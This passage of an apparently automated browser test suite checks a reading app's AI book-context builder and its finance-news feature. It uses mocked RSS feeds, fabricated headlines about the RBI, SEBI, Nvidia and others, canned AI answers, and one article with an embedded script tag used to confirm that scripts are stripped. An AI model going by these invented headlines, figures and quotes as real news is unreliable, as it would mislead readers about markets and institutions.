      { t: 'Page 12 of 50', x0: 220, x1: 310, y: 760, size: 9, g: 'F' },
    ]);
  });
  await a.evaluate(() => window.__ns.understandSheet(''));
  await a.waitForSelector('#sheet .ai-ans strong');
  const scanSent = aiCalls.at(-1).body.text;
  check('scanned page joins hyphenated word and strips page numbers', scanSent.includes('careful ledger') && !scanSent.includes('Page 12 of 50') && !/^12\b/.test(scanSent), scanSent);
  await a.evaluate(() => __back());

  // Book context tests: related earlier passage, no spoilers, after same-page only, 1000-page budget, no TOC/desc, size limits
  await a.evaluate(() => {
    const pages = [];
    pages[1] = { t: 'Title Page\n\nThe Harbour Ledger\nBy A. Writer' };
    pages[2] = { t: 'Copyright 2024. All rights reserved. ISBN 978-0-00-000000-0. Printed in India.' };
    pages[3] = { t: 'Vikram Patel arrived in Cochin in 1998 carrying a brass sextant and an old shipping manifest. ' + 'Early story context continues here smoothly. '.repeat(6) };
    pages[4] = { t: 'Ordinary chapter text about tides and monsoon schedules without mentioning that person. '.repeat(6) };
    pages[5] = { t: 'Before sentence on the previous page ends cleanly right at the border. '.repeat(50) };
    pages[6] = { t: 'Start of page six leading in. Vikram Patel opened the ledger again and smiled quietly. Same page trailing sentence after the selection. '.repeat(2) };
    pages[7] = { t: 'SPOILER_LATER_PAGE Vikram Patel vanishes in the final storm.' };
    const X = __ns.R.x;
    const orig = { epub: X.epub, P: X.P, N: X.N, toc: X.toc, raw: X.raw?.bind(X), textOf: X.textOf?.bind(X), rawC: X.rawC, scans: X.scans };
    window.__origX = orig;
    const P = [null, ...Object.keys(pages).sort((x, y) => x - y).map((k) => [{ t: pages[k].t, o: 0 }])];
    __ns.R.id = 'ctx-test-1';
    __ns.S.books.set('ctx-test-1', { title: 'The Harbour Ledger', author: 'A. Writer', pages: 7, drive: { off: 'text' } });
    __ns.R.N = 7;
    __ns.R.toc = [{ t: 'Arrival', p: 1 }, { t: 'The Ledger', p: 5 }];
    __ns.R.pos = { p: 6, o: 0 };
    __ns.R.x = { epub: true, P, N: 7, toc: __ns.R.toc, raw: async (n) => ({ n, rows: [], text: P[n]?.[0]?.t || '' }) };
  });
  await a.evaluate(() => window.__ns.understandSheet('Vikram Patel opened the ledger again and smiled quietly.', { p: 6, o: 31, p2: 6, o2: 86 }));
  await a.waitForSelector('#sheet .ai-ans strong');
  const ctxBody = aiCalls.at(-1).body;
  check('bookmind finds earlier intro passage in related', Array.isArray(ctxBody.related) && ctxBody.related.some((s) => s.startsWith('[page 3] ') && s.includes('Vikram Patel')), JSON.stringify(ctxBody.related));
  check('bookmind never includes later page spoilers in related or after', !JSON.stringify(ctxBody).includes('SPOILER_LATER_PAGE'));
  check('bookmind before crosses page border and where/toc/about set', ctxBody.where === 'page 6 of 7' && ctxBody.before.includes('previous page') && ctxBody.toc.includes('> The Ledger') && ctxBody.about.includes('Vikram Patel') && !ctxBody.about.includes('ISBN'), JSON.stringify({ where: ctxBody.where, toc: ctxBody.toc, about: ctxBody.about.slice(0, 80), bLen: ctxBody.before.length }));
  check('bookmind size limits enforced',
    ctxBody.text.length <= 6000 && ctxBody.before.length <= 3000 && (ctxBody.after || '').length <= 1500 &&
    (ctxBody.about || '').length <= 1500 && (ctxBody.toc || '').length <= 1500 && (ctxBody.where || '').length <= 80 &&
    (ctxBody.related || []).length <= 4 && (ctxBody.related || []).every((s) => s.length <= 700),
    JSON.stringify({ b: ctxBody.before.length, a: (ctxBody.after || '').length, ab: (ctxBody.about || '').length, t: (ctxBody.toc || '').length, r: (ctxBody.related || []).map((x) => x.length) }));
  await a.evaluate(() => __back());

  // 1,000-page book without contents or description stays fast (<= 1.8 s incl. overhead) & capped
  const bigRes = await a.evaluate(async () => {
    const BM = await import('./bookmind.js');
    const N = 1000;
    const P = [null];
    for (let i = 1; i <= N; i++) {
      P.push([{ t: i === 12 ? 'Meera Iyer discovered the hidden canal chart beneath the brass clock.' : `Page ${i} discusses ordinary weather and river levels across the valley for many sentences. `.repeat(3), o: 0 }]);
    }
    const fakeR = { id: 'big-1000', N, toc: [], pos: { p: 900, o: 0 }, x: { epub: true, P, N, toc: [] } };
    const t0 = performance.now();
    const c = await BM.buildContext(fakeR, window.__ns.S, { selText: 'Meera Iyer studied the hidden canal chart once more.', curPage: 900 });
    return { ms: Math.round(performance.now() - t0), related: c.related, aboutLen: c.about.length, toc: c.toc, where: c.where };
  });
  check('1000-page book without TOC/desc finishes fast and finds early page', bigRes.ms < 1800 && bigRes.related.some((s) => s.startsWith('[page 12] ')) && bigRes.toc === '' && bigRes.aboutLen > 80 && bigRes.where === 'page 900 of 1000', JSON.stringify(bigRes));

  // Tablet screenshot at 800x1340
  const tab = await device('AI-tab', { width: 800, height: 1340 });
  await routeAi(tab.context());
  await tab.reload(); await tab.waitForFunction(() => window.__ns?.S.booted);
  await tab.evaluate(() => localStorage.setItem('ns-ai-ok', '1'));
  await open(tab, 'Lamp.epub'); await shown(tab);
  await tab.evaluate(() => window.__ns.understandSheet('The lamp keeper checked the northern lantern every night before dusk and kept a careful ledger of the oil.'));
  await tab.waitForSelector('#sheet .ai-ans strong');
  await tab.waitForTimeout(150);
  await shot(tab, 'explain-answer-800');
  const over800 = await tab.evaluate(() => document.querySelector('#sheet').scrollWidth > document.querySelector('#sheet').clientWidth + 1);
  check('no horizontal overflow on 800x1340 explain sheet', !over800);
},
async news() {
  const mkRss = (items) => `<?xml version="1.0" encoding="UTF-8"?><rss version="2.0"><channel><title>Feed</title>${items.map((x) => `<item><title>${x.t}</title><link>${x.u}</link><description>${x.d}</description><pubDate>${x.p}</pubDate></item>`).join('')}</channel></rss>`;
  const nowStr = new Date().toUTCString();
  const ind1 = [
    { t: 'RBI keeps repo rate steady at 6.5% as retail inflation eases in Q3', u: 'https://www.livemint.com/markets/rbi-repo-rate-steady', d: 'The Reserve Bank of India monetary policy committee held rates unchanged to support growth.', p: nowStr },
    { t: 'SEBI tightens F&O expiry norms for index options and equity derivatives', u: 'https://www.livemint.com/markets/sebi-fo-rules', d: 'Market regulator SEBI introduced new margin and lot size rules for retail traders.', p: nowStr },
    { t: 'Celebrity wedding fashion week lookbook trends this season', u: 'https://www.livemint.com/markets/celebrity-wedding', d: 'Fluff story that must be filtered out of finance news.', p: nowStr },
  ];
  const ind3 = [
    { t: 'HDFC Bank quarterly net profit and stock rally 11% on Nifty banking credit growth', u: 'https://www.business-standard.com/finance/hdfc-bank-q3', d: 'India largest private bank posted strong earnings, loan growth, deposit growth and stable margins.', p: nowStr },
  ];
  const ind2 = [
    { t: 'RBI holds repo rate steady at 6.5% as retail inflation eases in Q3', u: 'https://economictimes.indiatimes.com/markets/rbi-repo-dup', d: 'Duplicate headline from another outlet that must be deduplicated.', p: nowStr },
    { t: 'Rupee strengthens against US dollar as FII inflows return to Nifty 50 stocks', u: 'https://economictimes.indiatimes.com/markets/rupee-fii-inflows', d: 'Foreign institutional investors bought Indian equities and sovereign bonds.', p: nowStr },
    { t: 'India 10-year G-Sec bond yield slips 6 bps after fiscal deficit target met', u: 'https://economictimes.indiatimes.com/markets/gsec-yield', d: 'Government securities rallied on disciplined borrowing calendar from Finance Ministry.', p: nowStr },
    { t: 'Reliance Industries capex plans lift Nifty Energy index higher in trade', u: 'https://economictimes.indiatimes.com/markets/reliance-capex', d: 'Energy and telecom expansion boosted analyst earnings estimates.', p: nowStr },
  ];
  const glob1 = [
    { t: 'Federal Reserve signals patient path on interest rate cuts amid sticky CPI', u: 'https://www.cnbc.com/2026/12/27/fed-rates-cpi.html', d: 'US Treasury yields climbed after Chair Jerome Powell highlighted services inflation.', p: nowStr },
    { t: 'US 10-year Treasury yield tops 4.4% ahead of quarterly bond auction', u: 'https://www.cnbc.com/2026/12/27/treasury-yield.html', d: 'Global bond markets repriced borrowing costs across Wall Street and emerging markets.', p: nowStr },
    { t: 'Nvidia earnings beat Wall Street estimates as data center AI revenue surges', u: 'https://www.cnbc.com/2026/12/27/nvidia-earnings.html', d: 'Chipmaker shares rallied in Nasdaq trade on strong cloud capital expenditure.', p: nowStr },
  ];
  const glob2 = [
    { t: 'ECB weighs another rate cut as Eurozone GDP growth slows in Q4', u: 'https://www.bbc.co.uk/news/business/ecb-rate-cut', d: 'European Central Bank officials flagged weaker manufacturing and export demand.', p: nowStr },
    { t: 'Brent crude oil prices fall 3% on higher OPEC output and softer global demand', u: 'https://www.bbc.co.uk/news/business/brent-crude-oil', d: 'Lower energy prices ease import bills for India and oil-importing economies.', p: nowStr },
    { t: 'Gold ETF inflows hit record high as central banks diversify dollar reserves', u: 'https://www.theguardian.com/business/gold-etf-reserves', d: 'Bullion gained as investors hedged against global trade tariffs and currency swings.', p: nowStr },
  ];
  const fullHtml = `<!doctype html><html><head><title>RBI holds repo rate</title></head><body><article><h1>RBI keeps repo rate steady at 6.5%</h1><p>The Reserve Bank of India (RBI) Monetary Policy Committee voted to keep the benchmark repo rate unchanged at 6.5 percent on Friday, citing moderating retail CPI inflation and resilient domestic GDP growth across manufacturing and services.</p><p>Governor Sanjay Malhotra noted that liquidity in the banking system remains comfortable while bond yields on the 10-year G-Sec eased by five basis points. Large lenders including HDFC Bank and State Bank of India saw steady treasury gains following the policy statement.</p><p>Analysts expect borrowing costs for home loans and corporate bonds to remain stable over the coming quarter, supporting equity inflows into the Nifty 50 and banking sector indices.</p><script>window.__evilNews = 1;</script></article></body></html>`;

  PAGES.set('https://www.livemint.com/rss/markets', { type: 'application/xml', body: mkRss(ind1) });
  PAGES.set('https://economictimes.indiatimes.com/markets/rssfeeds/1977021501.cms', { type: 'application/xml', body: mkRss(ind2) });
  PAGES.set('https://www.business-standard.com/rss/finance-103.rss', { type: 'application/xml', body: mkRss(ind3) });
  PAGES.set('https://www.livemint.com/rss/economy', { type: 'application/xml', body: mkRss([]) });
  PAGES.set('https://economictimes.indiatimes.com/news/economy/rssfeeds/1373380680.cms', { type: 'application/xml', body: mkRss([]) });
  PAGES.set('https://www.rbi.org.in/pressreleases_rss.xml', { type: 'application/xml', body: mkRss([]) });
  PAGES.set('https://search.cnbc.com/rs/search/combinedcms/view.xml?partnerId=wrss01&id=10000664', { type: 'application/xml', body: mkRss(glob1) });
  PAGES.set('https://search.cnbc.com/rs/search/combinedcms/view.xml?partnerId=wrss01&id=100727362', { type: 'application/xml', body: mkRss([]) });
  PAGES.set('https://feeds.bbci.co.uk/news/business/rss.xml', { type: 'application/xml', body: mkRss(glob2.slice(0, 2)) });
  PAGES.set('https://www.theguardian.com/uk/business/rss', { type: 'application/xml', body: mkRss(glob2.slice(2)) });
  PAGES.set('re:^https://(www\\.livemint|economictimes|www\\.cnbc|www\\.bbc|www\\.theguardian)', { type: 'text/html', body: fullHtml });

  let sebiOff = true; // this story cannot be fetched ahead, so that a tap on it has to wait (5b)
  const a = await device('News-phone', { width: 390, height: 844 });
  await a.route('**/_web?*', async (route) => { if (route.request().url().includes('sebi-fo-rules')) { if (sebiOff) return route.fulfill({ status: 404, body: '' }); await new Promise((r) => setTimeout(r, 700)); } await route.fallback(); });
  await a.evaluate(() => localStorage.setItem('ns-ai-sess', JSON.stringify({ s: 'news-sess', at: Date.now() })));
  const aiSent = [];
  const cors = { 'access-control-allow-origin': '*', 'access-control-allow-headers': '*', 'access-control-allow-methods': '*' };
  await a.context().route('https://nightstand-ai.pages.dev/**', async (r) => {
    const q = r.request();
    if (q.method() === 'OPTIONS') return r.fulfill({ status: 204, headers: cors });
    if (q.url().endsWith('/api/session')) return r.fulfill({ status: 200, headers: cors, contentType: 'application/json', body: '{"s":"news-sess"}' });
    const b = JSON.parse(q.postData()); aiSent.push(b);
    const ans = b.mode === 'news'
      ? '## In simple words\n\nThe RBI kept India’s main borrowing rate at 6.5% because prices are cooling down.\n\n## Every term, instrument, body, person & company\n\n- **RBI (Reserve Bank of India)**: India’s central bank that controls interest rates and money supply.\n- **Repo rate**: The interest rate at which banks borrow short-term money from the RBI.\n- **10-year G-Sec**: A 10-year Indian government bond used as the benchmark for long-term interest rates.\n- **HDFC Bank**: India’s largest private-sector bank.\n\n## What this affects & how\n\n- **Home & business loans**: EMIs stay steady instead of rising.\n- **Indian bonds & banks**: Bond prices rise slightly as yields fall, helping banks like HDFC Bank.'
      : b.mode === 'brief'
        ? 'Good morning. Here is your finance briefing. In India, the RBI held the repo rate steady at 6.5 percent as retail inflation cooled. Globally, the Federal Reserve stayed patient on rate cuts while Brent crude dipped.'
        : b.mode === 'xray'
          ? '## Headline numbers\n\n- **Working capital**: Cash flow and receivables trend highlighted [p. 1]\n\n## What is working well\n\n- Core operating profitability remains clear across chapters [p. 2]\n\n## Red flags & risks to watch\n\n- Receivables growing faster than sales can hide cash stress [p. 1]\n\n## Bottom line\n\nAlways compare cash flow against reported profit [p. 2].'
          : 'The **repo rate** is set by the **RBI** and directly guides bank loan and deposit rates across India.';
    return r.fulfill({ status: 200, headers: { ...cors, 'content-type': 'text/event-stream' }, body: `data: ${JSON.stringify({ t: ans })}\n\ndata: {"done":true,"left":58}\n\n` });
  });

  // 1. Phone header fits all 6 buttons on one row with zero horizontal overflow
  const hdr = await a.evaluate(() => {
    const row = document.querySelector('#lib > .row:first-child'), btns = [...row.querySelectorAll('.ic')].map((b) => b.getBoundingClientRect());
    return { n: btns.length, sameRow: btns.every((r) => Math.abs(r.top - btns[0].top) < 4), over: document.documentElement.scrollWidth > innerWidth + 1 };
  });
  check('phone header fits all 6 buttons on one row without overflow', hdr.n === 6 && hdr.sameRow && !hdr.over, JSON.stringify(hdr));

  // 2. Open Finance News: Top 5 India + Top 5 Global, fluff & duplicates filtered out
  await a.click('#libNews');
  await a.waitForSelector('#news .nw-card');
  const homeInfo = await a.evaluate(() => {
    const secs = [...document.querySelectorAll('#news .nw-sec')];
    const cards = (s) => [...s.querySelectorAll('.nw-card h3')].map((x) => x.textContent);
    return {
      india: cards(secs[0]),
      global: cards(secs[1]),
      over: document.querySelector('#news').shadowRoot.querySelector('.scroll').scrollWidth > innerWidth + 1,
      hasRefreshBtn: /refresh/i.test([...document.querySelectorAll('#news button')].map((b) => b.textContent).join(' ')),
    };
  });
  check('shows top 5 India and top 5 Global finance news', homeInfo.india.length === 5 && homeInfo.global.length === 5, JSON.stringify({ ind: homeInfo.india.length, glo: homeInfo.global.length }));
  check('filters out fluff and duplicate headlines', !homeInfo.india.some((t) => /celebrity|fashion/i.test(t)) && homeInfo.india.filter((t) => /repo rate/i.test(t)).length === 1, JSON.stringify(homeInfo.india));
  check('the news home has a Refresh button', homeInfo.hasRefreshBtn);
  check('news briefing fits phone width without horizontal overflow', !homeInfo.over);

  // 3. 6:00 AM edition rollover logic & same-day caching
  const webBefore = webLog.length;
  await a.evaluate(() => __back());
  await a.click('#libNews');
  await a.waitForSelector('#news .nw-card');
  check('reopening news same day uses cached 6 AM edition without refetching', webLog.slice(webBefore).filter((u) => /rss|xml|feeds|\.cms/.test(u) && !/gold|crude|natural|silver|copper|commodit|news\.google/i.test(u)).length === 0, `${webBefore} -> ${webLog.length}`);
  const roll = await a.evaluate(() => {
    const d559 = new Date(2026, 11, 28, 5, 59, 0).getTime();
    const d600 = new Date(2026, 11, 28, 6, 0, 0).getTime();
    return { before6: __news.editionDay(d559), at6: __news.editionDay(d600) };
  });
  check('6:00 AM boundary rolls over cleanly from previous day to today', roll.before6 === '2026-12-27' && roll.at6 === '2026-12-28', JSON.stringify(roll));
  // Simulate yesterday's cache -> checkMorning refreshes automatically after 6 AM
  const webBeforeMorning = webLog.length;
  await a.evaluate(async () => {
    const c = JSON.parse(localStorage.getItem('ns-news-v1'));
    c.day = '2020-01-01';
    localStorage.setItem('ns-news-v1', JSON.stringify(c));
    await __ns.S.save0('marks', 'cfg-news', { ...__ns.S.marks.get('cfg-news'), day: '2020-01-01' }, true); // the synced copy is yesterday's too
    await __news.checkMorning();
  });
  check('stale pre-6AM edition refreshes automatically to today', webLog.length > webBeforeMorning && await a.evaluate(() => __news.readCache().day === __news.editionDay()));

  // 4. Open a story: renders full free article, strips hostile scripts
  await a.locator('#news .nw-card', { hasText: 'RBI keeps repo rate' }).first().click();
  await a.waitForSelector('#news .nw-body p:not(.nw-status)');
  const artInfo = await a.evaluate(() => ({
    text: document.querySelector('#news .nw-body').innerText,
    evil: window.__evilNews || 0,
  }));
  check('opens full free article safely with scripts stripped', artInfo.text.includes('Monetary Policy Committee') && artInfo.text.includes('10-year G-Sec') && artInfo.evil === 0);

  // 5. Bulb button: one-time consent, sends mode=news, streams core simplification + terms + impact, caches on re-toggle
  await a.locator('#news .nw-actions button', { hasText: 'Simplify to the core' }).click();
  await btn(a, 'Allow').click();
  await a.waitForSelector('#news .nw-bulb-box li');
  await a.waitForTimeout(480);
  const bulbText = await a.locator('#news .nw-bulb-box').innerText();
  const bulbReq = aiSent.find((x) => x.mode === 'news');
  check('bulb sends mode=news with headline, source and full article', !!bulbReq && bulbReq.title.includes('RBI') && bulbReq.text.includes('Monetary Policy Committee'), JSON.stringify(bulbReq));
  check('bulb breakdown explains terms, instruments, bodies and impact', bulbText.includes('Reserve Bank of India') && bulbText.includes('Repo rate') && bulbText.includes('10-year G-Sec') && bulbText.includes('What this affects'), bulbText.slice(0, 300));
  const aiCountAfterBulb = aiSent.length;
  await a.locator('#news .nw-actions button', { hasText: 'Show original story' }).click();
  await a.waitForSelector('#news .nw-body:not([hidden])');
  await a.locator('#news .nw-actions button', { hasText: 'Simplify to the core' }).click();
  await a.waitForSelector('#news .nw-bulb-box:not([hidden])');
  check('toggling bulb off and back on reuses cached breakdown', aiSent.length === aiCountAfterBulb);
  // Switch back to original story for selection test
  await a.locator('#news .nw-actions button', { hasText: 'Show original story' }).click();

  // 5a2. A new morning: yesterday's stories at once, today's never pushed under someone who has scrolled down
  {
    const old = () => a.evaluate(async () => { __news.close(); const c = JSON.parse(localStorage.getItem('ns-news-v1')); c.day = '2020-01-01'; c.india = c.india.slice(1); localStorage.setItem('ns-news-v1', JSON.stringify(c)); await __ns.S.save0('marks', 'cfg-news', { ...__ns.S.marks.get('cfg-news'), day: '2020-01-01', india: c.india }, true); });
    let slowFeeds = true; const hold = async (route) => { if (slowFeeds && /rss|\.cms|xml/.test(route.request().url())) await new Promise((r) => setTimeout(r, 900)); await route.fallback(); }; await a.route('**/_web?*', hold);
    await old(); await a.click('#libNews'); await a.waitForSelector('#news .nw-card', { timeout: 700 });
    check('a new morning: yesterday’s stories show at once and Refresh is already at work', await a.evaluate(() => /Showing the 6 AM briefing from/.test(document.querySelector('#news').innerText) && document.querySelector('#news .nw-refresh').disabled));
    await a.waitForFunction(() => __news.readCache().day === __news.editionDay() && !/Showing the 6 AM/.test(document.querySelector('#news').innerText)); check('today’s take their place by themselves', await a.evaluate(() => !document.querySelector('#news .nw-refresh').disabled && !document.querySelector('#news .nw-new')));
    await old(); await a.click('#libNews'); await a.waitForSelector('#news .nw-card'); const t0 = await a.evaluate(() => { document.querySelector('#news').shadowRoot.querySelector('.scroll').scrollTop = 400; return document.querySelector('#news .nw-card h3').textContent; });
    await a.waitForSelector('#news .nw-new'); check('someone who has scrolled keeps their stories and gets a button', await a.evaluate((t) => document.querySelector('#news .nw-card h3').textContent === t, t0));
    await a.click('#news .nw-new'); check('the button shows today’s from the top', await a.evaluate(() => !document.querySelector('#news .nw-new') && document.querySelector('#news').shadowRoot.querySelector('.scroll').scrollTop === 0 && !/Showing the 6 AM/.test(document.querySelector('#news').innerText)));
    slowFeeds = false; await a.locator('#news .nw-card', { hasText: 'RBI' }).first().click(); await a.waitForSelector('#news .nw-body p:not(.nw-status)');
  }

  // 5b. Slow article load + immediate Bulb tap waits for full article (never sends only 1-line RSS summary)
  const slowUrl = 'https://www.livemint.com/markets/sebi-fo-rules';
  PAGES.set(slowUrl, {
    body: `<!doctype html><html><body><article><p>The Securities and Exchange Board of India introduced stricter margin and position limits for index options derivatives across NSE and BSE to protect retail participants from expiry-day volatility spikes.</p><p>Brokers and institutional market makers noted that intraday monitoring of delta-equivalent open interest will reduce sudden gamma squeezes while keeping liquidity healthy in benchmark contracts.</p></article></body></html>`,
  });
  await a.evaluate(() => __back()); // back to news home
  await a.waitForSelector('#news .nw-card');
  await a.waitForFunction((n) => __news.readyCount() >= n, 5); check('the stories on screen are ready before they are tapped', true); sebiOff = false;
  const aiCountBeforeSlow = aiSent.length;
  await a.locator('#news .nw-card', { hasText: 'SEBI' }).first().click();
  // Tap Bulb immediately while article is still loading
  await a.locator('#news .nw-actions button', { hasText: 'Simplify to the core' }).click();
  await a.waitForSelector('#news .nw-bulb-box li', { timeout: 10000 });
  const slowBulbReq = aiSent.slice(aiCountBeforeSlow).find((x) => x.mode === 'news');
  check('early bulb tap on slow article waits for full article before calling Gemini',
    !!slowBulbReq && slowBulbReq.text.includes('delta-equivalent open interest') && (await a.locator('#news .nw-bulb-banner').innerText()).includes('Full breakdown'),
    JSON.stringify(slowBulbReq));
  await a.unroute('**/_web?*');
  // Return to RBI story for selection + Q&A checks
  await a.evaluate(() => __back());
  await a.waitForSelector('#news .nw-card');
  await a.locator('#news .nw-card', { hasText: 'RBI keeps repo rate' }).first().click();
  await a.waitForSelector('#news .nw-body p:not(.nw-status)');

  // 6. Selecting a company/term/governing body shows Explain + Company bar, and Explain works with article context
  await a.evaluate(() => {
    const p = [...document.querySelectorAll('#news .nw-body p')].find((x) => x.textContent.includes('HDFC Bank'));
    const t = document.createTreeWalker(p, 4).nextNode(), i = t.data.indexOf('HDFC Bank');
    const r = document.createRange(); r.setStart(t, i); r.setEnd(t, i + 9);
    getSelection().removeAllRanges(); getSelection().addRange(r);
  });
  await a.waitForTimeout(150);
  const selInfo = await a.evaluate(() => {
    const bar = document.querySelector('#news').shadowRoot.querySelector('.sel-bar');
    return { shown: !bar.hidden, btns: [...bar.querySelectorAll('button:not([hidden])')].map((b) => b.textContent) };
  });
  check('selecting an entity offers Explain, Company and Copy', selInfo.shown && selInfo.btns.includes('Explain') && selInfo.btns.includes('Company'), JSON.stringify(selInfo));
  await a.evaluate(() => document.querySelector('#news').shadowRoot.querySelector('.sel-bar button').click());
  await a.waitForSelector('#sheet .ai-ans');
  check('Explain sheet receives the news article as context', aiSent.at(-1).text.includes('HDFC Bank') && aiSent.at(-1).title.includes('RBI'));
  await a.evaluate(() => __back());

  // 7. Inline Ask Gemini Q&A right inside the story
  await a.fill('#news .nw-form input', 'How does the repo rate affect HDFC Bank?');
  await a.click('#news .nw-form button');
  await a.waitForSelector('#news .nw-turn .nw-a strong');
  const qaReq = aiSent.at(-1);
  check('inline Ask Gemini sends mode=newsask with article context and streams answer', qaReq.mode === 'newsask' && qaReq.question.includes('repo rate') && qaReq.text.includes('Monetary Policy Committee') && (await a.locator('#news .nw-turn .nw-a').innerText()).includes('RBI'));

  // Any question is allowed: the other headlines and the talk so far go along; a word chosen in a story asks the same way
  await a.fill('#news .nw-form input', 'Who won the last cricket world cup?'); await a.click('#news .nw-form button'); await a.waitForFunction(() => document.querySelectorAll('#news .nw-turn')[1]?.querySelector('.nw-a strong') && document.querySelector('#news .nw-form button').disabled === false);
  const anyReq = aiSent.at(-1);
  check('a question about something else goes out with the talk so far and the other headlines', anyReq.mode === 'newsask' && anyReq.question.includes('cricket') && anyReq.prev.includes('Reader: How does the repo rate') && anyReq.related?.length > 0 && !anyReq.related.join().includes(anyReq.title), JSON.stringify([anyReq.prev, anyReq.related]));
  const live = await a.evaluate(async () => { const was = window.fetch, item = '<rss><channel><item><title>Natural gas jumps nine percent on a cold forecast - Mint</title><link>https://news.google.com/x</link><pubDate>' + new Date().toUTCString() + '</pubDate></item></channel></rss>';
    window.fetch = (u, o) => { u = decodeURIComponent(decodeURIComponent(String(u))); return u.includes('news.google.com') ? (window.__askedNews = u, Promise.resolve(new Response(item))) : u.includes('finance.yahoo') ? Promise.resolve(new Response(JSON.stringify({ chart: { result: [{ meta: { regularMarketPrice: u.includes('INR') ? 90 : 3500, regularMarketTime: Date.now() / 1000 } }] } }))) : was(u, o); };
    try { return await (await import('./news.js')).liveFor('What is the latest news about natural gas?'); } finally { window.fetch = was; } });
  check('a news question takes live prices and fresh news along', live.about.includes('Gold, world') && live.about.includes('1,01,2') && live.related.join().includes('cold forecast') && (await a.evaluate(() => __askedNews)).includes('q=natural gas'), JSON.stringify([live, await a.evaluate(() => window.__askedNews)]));
  await a.evaluate(() => __explain('RBI monetary policy decision', { news: async () => ({ about: 'Live prices: x', related: [] }), title: 'Upcoming market events' })); await a.waitForSelector('#sheet .ai-ans');
  check('a long name or an event in the news asks freely too, with a question', aiSent.at(-1).mode === 'newsask' && aiSent.at(-1).text.includes('RBI monetary') && aiSent.at(-1).question.length > 20, JSON.stringify(aiSent.at(-1))); await a.evaluate(() => __back()); aiSent.pop();
  check('a word chosen in the news may be asked about freely too', aiSent.at(-3).mode === 'newsask' && aiSent.at(-3).question.includes('HDFC Bank'), JSON.stringify(aiSent.at(-3)));

  // 8. Back navigation: story -> briefing -> library cleanly
  // First verify News <-> Course auto-links inside the open story
  const courseLinkCount = await a.locator('#news .nw-learn-box button').count();
  check('story shows matching Finance Course lesson links', courseLinkCount >= 2, String(courseLinkCount));
  await a.locator('#news .nw-learn-box button', { hasText: 'central bank' }).first().click();
  await a.waitForSelector('.ln-body p');
  check('tapping a Course link opens that exact Finance Course lesson', (await a.locator('.ln h1').innerText()).toLowerCase().includes('central bank'));
  await a.evaluate(() => { while (window.__learnBack?.()) ; });

  // 8b. Watchlist & Morning Audio Briefing on News home
  await a.click('#libNews');
  await a.waitForSelector('#news .nw-card');
  await a.locator('#news .nw-watch button', { hasText: 'Watchlist' }).click();
  await btn(a, '+ RBI').click();
  await a.waitForFunction(() => __ns.More.live('watch').length === 1);
  await btn(a, '+ HDFC Bank').click();
  await a.waitForFunction(() => __ns.More.live('watch').length === 2);
  await a.evaluate(() => __back());
  await a.waitForFunction(() => document.querySelectorAll('#news .nw-wbadge').length >= 2);
  const watchInfo = await a.evaluate(() => ({
    badges: [...document.querySelectorAll('#news .nw-wbadge')].map((x) => x.textContent),
    saved: __ns.More.live('watch').length,
  }));
  check('watchlist highlights matching news stories and saves to synced list', watchInfo.saved === 2 && watchInfo.badges.some((b) => b.includes('RBI')) && watchInfo.badges.some((b) => b.includes('HDFC Bank')), JSON.stringify(watchInfo));

  // Morning Audio Briefing uses Gemini brief mode and speaks sentence-by-sentence
  await a.evaluate(() => { window.__spoken = []; window.Native.speak = (id, t) => { window.__spoken.push(t); setTimeout(() => window.__spoke?.(id, true), 20); }; });
  await a.locator('#news .nw-audio button').first().click();
  await a.waitForFunction(() => (window.__spoken || []).length >= 2, null, { timeout: 10000 });
  const briefReq = aiSent.find((x) => x.mode === 'brief');
  check('morning audio briefing requests mode=brief and reads aloud', !!briefReq && (await a.evaluate(() => window.__spoken.join(' '))).includes('Good morning'));
  await a.evaluate(() => { while (window.__newsBack?.()) ; });
  check('back returns cleanly to the library', await a.evaluate(() => document.querySelector('#news').hidden && !document.querySelector('#lib').inert));

  // 9. Finance news counts in Your reading stats (stories read + reading minutes)
  await a.evaluate(() => {
    const d = new Date().toLocaleDateString('en-CA');
    for (let i = 0; i < 12; i++) { __ns.Cloud.addPages('news', 1, d); __ns.Cloud.noteRead('news', (e) => { e.m++; e.k = 'n'; e.t = 'Finance news'; e.shelf = 'Finance news'; }); }
  });
  await a.click('#libStats');
  await stOpen(a, 'news');
  const newsSt = await a.locator('#sheet [data-k=news]').innerText();
  check('stats shows Finance news line with stories read and time spent', newsSt.includes('2 stories read') && newsSt.includes('12 pages'), newsSt.replace(/\s+/g, ' '));
  await stOpen(a, 'what');
  const whatSt = await a.locator('#sheet [data-k=what]').innerText();
  check('Finance news appears in What you read breakdown', whatSt.includes('Finance news') && whatSt.includes('12 pages'), whatSt.replace(/\s+/g, ' '));
  await a.evaluate(() => __back());

  // 10. Annual Report / Research PDF Finance X-Ray with clickable page jumps & Save in Notes
  await open(a, 'Finance').catch(() => {});
  await btn(a, 'Deep').click();
  await btn(a, 'One.pdf').click();
  await shown(a);
  await a.evaluate(() => __ns.openXray());
  await a.waitForSelector('#sheet button.chip', { timeout: 10000 });
  const xrayText = await a.locator('#sheet').innerText();
  const xrayReq = aiSent.find((x) => x.mode === 'xray');
  check('Finance X-Ray sends mode=xray with [p. N] pages and renders clickable page chips', !!xrayReq && xrayReq.text.includes('[p. 1]') && xrayText.includes('Headline numbers') && xrayText.includes('Red flags') && xrayText.includes('p. 2 →'), xrayText.slice(0, 260));
  await btn(a, 'Save in Notes').click();
  await btn(a, 'p. 2 →').click();
  await a.waitForFunction(() => __ns.R.pos.p === 2, null, { timeout: 10000 });
  check('tapping a Finance X-Ray page chip jumps straight to that page and note saved', await a.evaluate(() => __ns.R.pos.p === 2 && __ns.S.marks.has(__ns.R.id + '/xray')));
  await back(a);

  // 11. Weekly 2-Minute Recall Review across words, highlights, course, and news
  await a.evaluate(() => {
    __ns.More.keepWord('repo rate', 'The rate at which banks borrow from the RBI.', 'RBI kept the repo rate steady.', [...__ns.S.books.keys()][0], 1, 0);
  });
  await a.click('#libNotes');
  await btn(a, 'Recall review').click();
  await btn(a, 'Show answer').waitFor();
  const rPrompt = await a.locator('#sheet').innerText();
  check('Recall review builds cards across words, notes, course and news', rPrompt.includes('Recall · 1 of'), rPrompt.slice(0, 200));
  await btn(a, 'Show answer').click();
  await btn(a, 'Got it').click();
  check('marking Got it saves spaced-recall schedule to synced list', await a.evaluate(() => __ns.More.live('recall').length >= 1));
  await a.evaluate(() => __back());

  // 12. Commodity tabs: one Top 5 each, junk and off-topic stories left out
